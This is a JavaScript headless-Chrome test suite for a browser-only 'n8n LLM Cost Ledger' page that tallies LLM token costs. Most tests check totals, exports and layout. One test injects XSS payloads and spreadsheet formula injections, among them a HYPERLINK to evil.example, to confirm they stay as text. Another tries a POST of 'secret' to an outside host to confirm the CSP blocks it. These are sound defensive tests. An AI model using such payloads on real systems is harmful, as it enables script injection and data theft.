// Headless-browser test of index.html. No screenshots and no images: every check is text or a number.
//   node tests/browser.test.mjs
// Needs a headless Chrome: looks for CHROME_PATH, then the Playwright headless shell.
// It talks to Chrome over the DevTools protocol with Node's built-in WebSocket, so it has no dependencies.
import test from 'node:test';
import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { startServer } from '../tools/serve.mjs';
import { generate } from '../tools/make_executions.mjs';
import { formatUsd } from '../src/ledger.js';
import { fmtInt } from '../src/report.js';

const here = path.dirname(fileURLToPath(import.meta.url));
const root = path.join(here, '..');
const samples = path.join(root, 'samples');
const PRICES_RAW = JSON.parse(readFileSync(path.join(root, 'prices.example.json'), 'utf8'));
const truth = JSON.parse(readFileSync(path.join(samples, 'truth.json'), 'utf8'));
const RAW = JSON.parse(readFileSync(path.join(samples, 'executions.json'), 'utf8'));
const AGG = Object.keys(truth.totals);

function findChrome() {
  const cands = [process.env.CHROME_PATH];
  if (process.env.LOCALAPPDATA) {
    for (const v of ['1243', '1194']) cands.push(path.join(process.env.LOCALAPPDATA, 'ms-playwright', `chromium_headless_shell-${v}`, 'chrome-headless-shell-win64', 'chrome-headless-shell.exe'));
  }
  return cands.find((c) => c && existsSync(c)) || null;
}
const chromePath = findChrome();
const skip = chromePath ? false : 'no headless Chrome found (set CHROME_PATH)';

class Cdp {
  constructor(url) {
    this.ws = new WebSocket(url);
    this.id = 0;
    this.pending = new Map();
    this.handlers = [];
    this.opened = new Promise((res, rej) => { this.ws.onopen = res; this.ws.onerror = () => rej(new Error('websocket error')); });
    this.ws.onmessage = (ev) => {
      const msg = JSON.parse(ev.data);
      if (msg.id && this.pending.has(msg.id)) {
        const { res, rej } = this.pending.get(msg.id);
        this.pending.delete(msg.id);
        if (msg.error) rej(new Error(msg.error.message)); else res(msg.result);
      } else if (msg.method) for (const h of this.handlers) h(msg);
    };
  }
  send(method, params = {}, sessionId) {
    const id = ++this.id;
    this.ws.send(JSON.stringify({ id, method, params, sessionId }));
    return new Promise((res, rej) => this.pending.set(id, { res, rej }));
  }
  on(fn) { this.handlers.push(fn); }
  close() { this.ws.close(); }
}

const S = { server: null, chrome: null, cdp: null, sid: null, tmp: null, errors: [], requests: [], failed: [], statuses: [], reqUrl: new Map(), base: null };
const out = {};

async function ev(expression) {
  const r = await S.cdp.send('Runtime.evaluate', { expression, returnByValue: true, awaitPromise: true }, S.sid);
  if (r.exceptionDetails) throw new Error('page eval failed: ' + (r.exceptionDetails.exception?.description || r.exceptionDetails.text));
  return r.result.value;
}
async function waitFor(fn, what, ms = 120000) {
  const t0 = Date.now();
  for (;;) {
    const v = await fn();
    if (v) return v;
    if (Date.now() - t0 > ms) throw new Error('timeout waiting for ' + what);
    await new Promise((r) => setTimeout(r, 100));
  }
}
const idle = () => waitFor(async () => !(await ev('ledgerApp.isBusy()')), 'page idle');
const J = async (expr) => JSON.parse(await ev(`JSON.stringify(${expr})`));
const totals = () => J('ledgerApp.getReport()?.totals ?? null');
const click = (sel) => ev(`document.querySelector(${JSON.stringify(sel)}).click()`);
const textOf = (sel) => ev(`document.querySelector(${JSON.stringify(sel)})?.textContent ?? null`);
async function setValue(sel, v) {
  await ev(`(() => { const e = document.querySelector(${JSON.stringify(sel)}); e.value = ${JSON.stringify(v)}; e.dispatchEvent(new Event('input', {bubbles: true})); })()`);
}
async function setPrice(model, field, v) {
  await ev(`(() => { const r = [...document.querySelectorAll('#price-rows tr')].find((x) => x.querySelector('.p-model').value === ${JSON.stringify(model)}); const e = r.querySelector('${field}'); e.value = ${JSON.stringify(String(v))}; e.dispatchEvent(new Event('input', {bubbles: true})); })()`);
}
async function upload(sel, files) {
  const { result } = await S.cdp.send('Runtime.evaluate', { expression: `document.querySelector(${JSON.stringify(sel)})` }, S.sid);
  await S.cdp.send('DOM.setFileInputFiles', { files, objectId: result.objectId }, S.sid);
}
async function reset() {
  await click('#clear-all');
  await ev(`(() => { for (const [id, v] of [['since',''],['until',''],['client-map',''],['tag-prefix','client:'],['default-client','untagged']]) { const e = document.getElementById(id); e.value = v; e.dispatchEvent(new Event('input', {bubbles: true})); } })()`);
  await click('#reset-prices');
  await idle();
}
async function loadSample() {
  await click('#load-sample');
  await waitFor(async () => (await totals())?.executions > 0, 'sample report');
  await idle();
}
const sameAsTruth = (t, label) => { for (const k of AGG) assert.equal(t[k], truth.totals[k], `${label}: totals.${k}`); };

async function launch() {
  S.server = await startServer(0);
  S.base = `http://127.0.0.1:${S.server.port}/`;
  S.tmp = mkdtempSync(path.join(os.tmpdir(), 'ledger-chrome-'));
  S.chrome = spawn(chromePath, ['--no-sandbox', '--disable-gpu', '--remote-debugging-port=0', `--user-data-dir=${S.tmp}`, '--no-first-run', 'about:blank'], { stdio: ['ignore', 'ignore', 'pipe'] });
  const wsUrl = await new Promise((resolve, reject) => {
    let buf = '';
    const t = setTimeout(() => reject(new Error('Chrome did not report a DevTools port')), 30000);
    S.chrome.stderr.on('data', (d) => { buf += d; const m = buf.match(/DevTools listening on (ws:\/\/\S+)/); if (m) { clearTimeout(t); resolve(m[1]); } });
    S.chrome.on('exit', (c) => reject(new Error('Chrome exited early: ' + c)));
  });
  S.cdp = new Cdp(wsUrl);
  await S.cdp.opened;
  const { targetId } = await S.cdp.send('Target.createTarget', { url: 'about:blank' });
  const { sessionId } = await S.cdp.send('Target.attachToTarget', { targetId, flatten: true });
  S.sid = sessionId;
  S.cdp.on((m) => {
    if (m.sessionId !== S.sid) return;
    const p = m.params;
    if (m.method === 'Runtime.exceptionThrown') S.errors.push('exception: ' + (p.exceptionDetails.exception?.description || p.exceptionDetails.text));
    else if (m.method === 'Runtime.consoleAPICalled' && p.type === 'error') S.errors.push('console.error: ' + p.args.map((a) => a.value ?? a.description).join(' '));
    else if (m.method === 'Network.requestWillBeSent') { S.requests.push({ url: p.request.url, method: p.request.method, hasBody: !!p.request.postData || !!p.request.hasPostData }); S.reqUrl.set(p.requestId, p.request.url); }
    else if (m.method === 'Network.loadingFailed') S.failed.push({ url: S.reqUrl.get(p.requestId) ?? '', error: p.errorText, blocked: p.blockedReason ?? null });
    else if (m.method === 'Network.responseReceived') S.statuses.push({ url: p.response.url, status: p.response.status });
  });
  for (const d of ['Page', 'Runtime', 'Network', 'DOM']) await S.cdp.send(d + '.enable', {}, S.sid);
  await S.cdp.send('Emulation.setDeviceMetricsOverride', { width: 1280, height: 900, deviceScaleFactor: 1, mobile: false }, S.sid);
  await S.cdp.send('Page.navigate', { url: S.base }, S.sid);
  await waitFor(() => ev('!!(window.ledgerApp && window.ledgerApp.ready)'), 'page ready', 20000);
}

test.before(async () => { if (!skip) await launch(); });
test.after(async () => {
  try { S.cdp?.close(); } catch {}
  try { S.chrome?.kill(); } catch {}
  try { S.server?.server.close(); } catch {}
  await new Promise((r) => setTimeout(r, 500));
  try { rmSync(S.tmp, { recursive: true, force: true, maxRetries: 3 }); } catch {}
  mkdirSync(path.join(here, 'results'), { recursive: true });
  writeFileSync(path.join(here, 'results', 'browser-metrics.json'), JSON.stringify(out, null, 2) + '\n');
});

test('page loads with no console errors, exceptions, failed or 4xx requests', { skip }, async () => {
  assert.deepEqual(S.errors, []);
  assert.deepEqual(S.failed, []);
  assert.deepEqual(S.statuses.filter((s) => s.status >= 400), []);
  assert.equal(await ev('document.title'), 'n8n LLM Cost Ledger');
  const text = await ev('document.body.innerText');
  assert.match(text, /Your files stay in this browser tab/);
  assert.match(text, /sends nothing anywhere/);
  assert.match(text, /meter, not a brake/);
  const csp = await ev('document.querySelector(\'meta[http-equiv="Content-Security-Policy"]\').content');
  assert.match(csp, /default-src 'none'/);
  assert.match(csp, /connect-src 'self'/);
  assert.doesNotMatch(csp, /unsafe-inline|unsafe-eval/);
  assert.equal(await ev('document.querySelectorAll("#price-rows tr").length'), 4);
  assert.match(await textOf('#price-notice'), /EXAMPLE VALUES ONLY/);
  assert.equal(await ev('document.getElementById("results").hidden'), true);
  out.pageLoad = { consoleErrors: S.errors.length, failedRequests: S.failed.length, httpErrors: 0, requests: S.requests.length };
});

test('sample button: the page shows the ground-truth numbers, in the DOM and in the result', { skip }, async () => {
  await loadSample();
  sameAsTruth(await totals(), 'result');
  for (const [key, want] of [['executions', fmtInt(truth.totals.executions)], ['calls', fmtInt(truth.totals.calls)], ['inputTokensReported', fmtInt(truth.totals.inputTokensReported)], ['outputTokensEstimated', fmtInt(truth.totals.outputTokensEstimated)], ['costReported', formatUsd(truth.totals.costReportedNano, 4)], ['callsUnknown', fmtInt(truth.totals.callsUnknown)], ['callsFailed', fmtInt(truth.totals.callsFailed)], ['unpricedCalls', fmtInt(truth.totals.unpricedCalls)]]) {
    assert.equal(await textOf(`[data-total="${key}"]`), want, 'card ' + key);
  }
  for (const [client, t] of Object.entries(truth.byClient)) {
    const cell = await ev(`(() => { const th = [...document.querySelectorAll('#by-client th[scope=row] .name')].find((n) => n.textContent === ${JSON.stringify(client)}); return th ? th.closest('tr').querySelector('[data-key=costReportedNano]').textContent : null; })()`);
    assert.equal(cell, formatUsd(t.costReportedNano), 'by-client cost for ' + client);
  }
  assert.equal(await ev('document.querySelectorAll("#by-workflow tbody tr").length'), 7);
  assert.equal(await ev('document.querySelectorAll("#by-execution tbody tr").length'), 200);
  assert.match(await textOf('#result-line'), /2,000 executions in the period, 1,900 ran an LLM/);
  assert.equal(await ev('document.getElementById("results").hidden'), false);
  out.sample = { cards: 13, byClientRows: Object.keys(truth.byClient).length, executionRowsShown: 200 };
});

test('file pickers: executions alone, then with the workflows file, equal the ground truth', { skip }, async () => {
  await reset();
  await upload('#exec-files', [path.join(samples, 'executions.json')]);
  await waitFor(async () => (await totals())?.calls > 0, 'executions loaded');
  await idle();
  const before = await J('ledgerApp.getReport().summary');
  assert.equal(before.executionsScanned, 2000);
  assert.equal(before.executionsWithLlm, 1895, 'the 5 too-large runs cannot be recognised without the workflows list');
  await upload('#wf-file', [path.join(samples, 'workflows.json')]);
  await waitFor(async () => (await J('ledgerApp.getReport().summary')).executionsWithLlm === 1900, 'workflows applied');
  await idle();
  sameAsTruth(await totals(), 'after workflows');
  assert.match(await textOf('#file-list'), /executions.json: 2,000 executions/);
});

test('a second file with the same executions is counted once', { skip }, async () => {
  const dup = path.join(S.tmp, 'overlap.json');
  writeFileSync(dup, JSON.stringify({ data: RAW.slice(0, 300), nextCursor: 'abc' }));
  await upload('#exec-files', [path.join(samples, 'executions.json'), dup]);
  await waitFor(async () => (await J('ledgerApp.getReport().summary')).duplicatesDropped === 300, 'duplicates dropped');
  await idle();
  sameAsTruth(await totals(), 'with overlap');
  assert.match(await textOf('#result-line'), /300 repeated ids counted once/);
});

test('editing a price changes the cost by exactly the amount the tokens say', { skip }, async () => {
  const mini = truth.byModel['gpt-4o-mini'];
  await setPrice('gpt-4o-mini', '.p-in', '0.30');
  await idle();
  const t = await totals();
  assert.equal(t.costReportedNano, truth.totals.costReportedNano + 150 * mini.inputTokensReported);
  assert.equal(t.costEstimatedNano, truth.totals.costEstimatedNano + 150 * mini.inputTokensEstimated);
  assert.equal(t.inputTokensReported, truth.totals.inputTokensReported, 'token counts do not move with prices');
  await setPrice('gpt-4o-mini', '.p-in', '0.15');
  await idle();
  sameAsTruth(await totals(), 'price restored');
});

test('removing a price leaves tokens counted and flags the model as unpriced', { skip }, async () => {
  const claude = truth.byModel['claude-3-5-haiku'];
  await ev(`(() => { const r = [...document.querySelectorAll('#price-rows tr')].find((x) => x.querySelector('.p-model').value === 'claude-3-5-haiku'); r.querySelector('button').click(); })()`);
  await idle();
  const rep = await J('ledgerApp.getReport()');
  assert.equal(rep.totals.costReportedNano, truth.totals.costReportedNano - claude.costReportedNano);
  assert.equal(rep.totals.unpricedCalls, truth.totals.unpricedCalls + claude.callsReported + claude.callsEstimated);
  assert.equal(rep.totals.inputTokensReported, truth.totals.inputTokensReported);
  assert.deepEqual(rep.summary.unpricedModels, ['claude-3-5-haiku', 'llama-3.1-8b-instant']);
  assert.match(await ev('document.querySelector(".notices").textContent'), /claude-3-5-haiku/);
  await click('#reset-prices');
  await idle();
  sameAsTruth(await totals(), 'prices reset');
});

test('the "I checked these prices" box removes the example label and nothing else', { skip }, async () => {
  assert.equal(await ev('document.getElementById("price-notice").hidden'), false);
  assert.match(await ev('document.querySelector(".notices").textContent'), /example values/);
  await click('#prices-checked');
  await idle();
  const rep = await J('ledgerApp.getReport()');
  assert.equal(rep.config.priceTable.example, false);
  assert.equal(await ev('document.getElementById("price-notice").hidden'), true);
  assert.doesNotMatch(await ev('document.querySelector(".notices").textContent'), /example values/);
  assert.equal(rep.totals.costReportedNano, truth.totals.costReportedNano);
  await click('#prices-checked');
  await idle();
});

test('period and client rule: counts match the raw data, bad JSON is reported not fatal', { skip }, async () => {
  const lo = Date.parse('2026-10-05T00:00:00Z');
  const hi = Date.parse('2026-10-16T00:00:00Z');
  const want = RAW.filter((e) => Date.parse(e.startedAt) >= lo && Date.parse(e.startedAt) < hi).length;
  await setValue('#since', '2026-10-05');
  await setValue('#until', '2026-10-16');
  await idle();
  const s = await J('ledgerApp.getReport().summary');
  assert.equal(s.executionsScanned, want);
  assert.equal(s.outsideWindow, 2000 - want);
  await setValue('#since', '');
  await setValue('#until', '');
  await setValue('#client-map', '{"workflowName": {"Shared summariser": "Shared costs"}}');
  await idle();
  const clients = (await J('ledgerApp.getReport().byClient')).map((c) => c.client).sort();
  assert.deepEqual(clients, ['Alder Dental', 'Birch Logistics', 'Cedar Realty', 'Shared costs']);
  await setValue('#client-map', '{broken');
  await idle();
  assert.match(await textOf('#map-status'), /not valid JSON/);
  assert.ok((await totals()).executions > 0, 'report still shown');
  await setValue('#client-map', '');
  await setValue('#tag-prefix', 'none:');
  await idle();
  const noTags = await J('ledgerApp.getReport().byClient');
  assert.deepEqual(noTags.map((c) => c.client), ['untagged'], 'with another prefix no workflow names a client');
  await setValue('#tag-prefix', 'team:');
  await idle();
  assert.deepEqual((await J('ledgerApp.getReport().byClient')).map((c) => c.client).sort(), ['support', 'untagged'], 'the prefix is the only thing that picks a client out of a tag');
  await setValue('#tag-prefix', 'client:');
  await idle();
  sameAsTruth(await totals(), 'rule restored');
  out.period = { rawInWindow: want };
});

test('exports: CSV rows, JSON and static HTML are the report', { skip }, async () => {
  const csv = await ev('ledgerApp.getExport("executions")');
  assert.equal(csv.trimEnd().split('\r\n').length, 1901);
  assert.equal((await ev('ledgerApp.getExport("byClient")')).trimEnd().split('\r\n').length, 1 + Object.keys(truth.byClient).length);
  assert.equal((await ev('ledgerApp.getExport("byModel")')).trimEnd().split('\r\n').length, 1 + Object.keys(truth.byModel).length);
  assert.equal(JSON.parse(await ev('ledgerApp.getExport("json")')).totals.calls, truth.totals.calls);
  const html = await ev('ledgerApp.getExport("html")');
  assert.match(html, /^<!doctype html>/);
  assert.ok(!/<script/i.test(html));
  assert.match(html, /<style>\s*:root/, 'report.css was inlined');
  assert.equal(await ev('document.querySelectorAll("#export-buttons button").length'), 6);
  assert.equal(await ev('[...document.querySelectorAll("#export-buttons button")].every((b) => !b.disabled)'), true);
});

test('hostile workflow, client and model names stay text; CSV cells are neutralised', { skip }, async () => {
  await reset();
  const evil = path.join(S.tmp, 'evil.json');
  const node = { name: 'OpenAI Chat Model', type: '@n8n/n8n-nodes-langchain.lmChatOpenAi', parameters: { model: '<img src=x onerror="window.__pwned=1">' } };
  const mk = (id, name, tag) => ({ id, workflowId: 'W' + id, status: 'success', startedAt: '2026-10-05T10:00:00.000Z', data: { resultData: { runData: { 'OpenAI Chat Model': [{ executionStatus: 'success', data: { ai_languageModel: [[{ json: { tokenUsage: { promptTokens: 5, completionTokens: 5, totalTokens: 10 } } }]] } }] } } }, workflowData: { id: 'W' + id, name, nodes: [node], tags: [{ name: tag }] } });
  writeFileSync(evil, JSON.stringify([mk(1, '=HYPERLINK("http://evil.example","x")', 'client:@SUM(A1)'), mk(2, '<img src=x onerror="window.__pwned=1">', 'client:<script>window.__pwned=2</script>')]));
  await upload('#exec-files', [evil]);
  await waitFor(async () => (await totals())?.calls === 2, 'hostile file loaded');
  await idle();
  await new Promise((r) => setTimeout(r, 400));
  assert.equal(await ev('document.querySelectorAll("#report img, #report script").length'), 0, 'no element was created from the text');
  assert.equal(await ev('typeof window.__pwned'), 'undefined');
  assert.match(await ev('document.getElementById("report").innerText'), /<img src=x onerror=/, 'the text is shown as text');
  const csv = await ev('ledgerApp.getExport("executions")');
  assert.ok(csv.includes(`"'=HYPERLINK(""http://evil.example"",""x"")"`));
  assert.ok(/(^|,)'@SUM\(A1\)(,|\r)/m.test(csv));
  assert.deepEqual(S.errors, []);
});

test('phone width (375 px): the page itself never scrolls sideways, only the wide tables do', { skip }, async () => {
  await reset();
  await loadSample();
  await S.cdp.send('Emulation.setDeviceMetricsOverride', { width: 375, height: 800, deviceScaleFactor: 1, mobile: false }, S.sid);
  await new Promise((r) => setTimeout(r, 300));
  const m = await J(`(() => {
    const outside = [...document.querySelectorAll('main *')].filter((e) => !e.closest('.tablewrap'));
    const wraps = [...document.querySelectorAll('.tablewrap')];
    return {
      viewport: document.documentElement.clientWidth,
      docScrollWidth: document.documentElement.scrollWidth,
      bodyScrollWidth: document.body.scrollWidth,
      maxRightOutsideTables: Math.round(Math.max(...outside.map((e) => e.getBoundingClientRect().right))),
      tableBoxes: wraps.length,
      tableBoxesThatScroll: wraps.filter((w) => w.scrollWidth > w.clientWidth).length,
      tableBoxesWiderThanScreen: wraps.filter((w) => w.getBoundingClientRect().right > document.documentElement.clientWidth + 1).length,
    };
  })()`);
  out.phone = m;
  assert.ok(m.docScrollWidth <= m.viewport, `document scrollWidth ${m.docScrollWidth} vs viewport ${m.viewport}`);
  assert.ok(m.bodyScrollWidth <= m.viewport, 'body does not overflow');
  assert.ok(m.maxRightOutsideTables <= m.viewport + 1, `rightmost edge outside the tables ${m.maxRightOutsideTables} vs ${m.viewport}`);
  assert.equal(m.tableBoxesWiderThanScreen, 0, 'every table box fits the screen');
  assert.ok(m.tableBoxesThatScroll >= 4, 'wide tables scroll inside their own box');
  await S.cdp.send('Emulation.setDeviceMetricsOverride', { width: 1280, height: 900, deviceScaleFactor: 1, mobile: false }, S.sid);
});

test('10,000 executions (20 MB) load, and the numbers equal the ground truth', { skip }, async () => {
  await reset();
  const big = generate({ executions: 10000, prices: PRICES_RAW });
  const file = path.join(S.tmp, 'big.json');
  writeFileSync(file, JSON.stringify(big.executions));
  const wf = path.join(S.tmp, 'big-workflows.json');
  writeFileSync(wf, JSON.stringify({ data: big.workflows }));
  await upload('#wf-file', [wf]);
  await idle();
  const t0 = Date.now();
  await upload('#exec-files', [file]);
  await waitFor(async () => (await totals())?.calls > 0, 'big file report', 180000);
  await idle();
  const ms = Date.now() - t0;
  const t = await totals();
  for (const k of Object.keys(big.truth.totals)) assert.equal(t[k], big.truth.totals[k], `10k totals.${k}`);
  out.big = { executions: 10000, fileMiB: +(Buffer.byteLength(JSON.stringify(big.executions)) / 1048576).toFixed(1), msFromPickToReport: ms };
  assert.ok(ms < 60000, 'took ' + ms + ' ms');
});

test('privacy: only this page, its own files and the sample were requested; nothing was sent; the page cannot call out', { skip }, async () => {
  const origin = new URL(S.base).origin;
  const external = S.requests.filter((r) => /^https?:/.test(r.url) && new URL(r.url).origin !== origin);
  assert.deepEqual(external, [], 'no request left this computer');
  assert.ok(S.requests.every((r) => r.method === 'GET'), 'every request is a GET');
  assert.ok(S.requests.every((r) => !r.hasBody), 'no request has a body');
  const paths = new Set(S.requests.filter((r) => r.url.startsWith(origin)).map((r) => new URL(r.url).pathname));
  for (const p of paths) assert.ok(p === '/' || p === '/prices.example.json' || p.startsWith('/src/') || p.startsWith('/samples/'), 'unexpected path ' + p);
  S.failed.length = 0;
  const probes = JSON.parse(await ev(`(async () => JSON.stringify(await (async () => {
    const r = {};
    try { await fetch('https://example.com/collect', { method: 'POST', body: 'secret' }); r.fetch = 'sent'; } catch (e) { r.fetch = 'blocked: ' + e.name; }
    try { const img = new Image(); img.src = 'https://example.com/pixel.png'; await new Promise((res) => { img.onload = res; img.onerror = res; setTimeout(res, 800); }); r.img = img.complete && img.naturalWidth > 0 ? 'loaded' : 'blocked'; } catch (e) { r.img = 'blocked'; }
    try { const s = document.createElement('script'); s.src = 'https://example.com/x.js'; document.head.appendChild(s); await new Promise((res) => { s.onload = () => { r.script = 'loaded'; res(); }; s.onerror = () => { r.script = 'blocked'; res(); }; setTimeout(res, 800); }); } catch (e) { r.script = 'blocked'; }
    return r;
  })()))()`));
  out.cspProbes = probes;
  assert.equal(probes.fetch, 'blocked: TypeError');
  assert.equal(probes.img, 'blocked');
  assert.equal(probes.script, 'blocked');
  assert.ok(S.failed.filter((f) => f.url.includes('example.com')).every((f) => f.blocked === 'csp'), 'every outside request was stopped by the Content-Security-Policy');
  assert.ok(S.statuses.every((s) => !s.url.includes('example.com')), 'no response ever came back from outside');
  out.network = { totalRequests: S.requests.length, externalRequests: external.length, nonGet: S.requests.filter((r) => r.method !== 'GET').length, paths: [...paths].length };
});
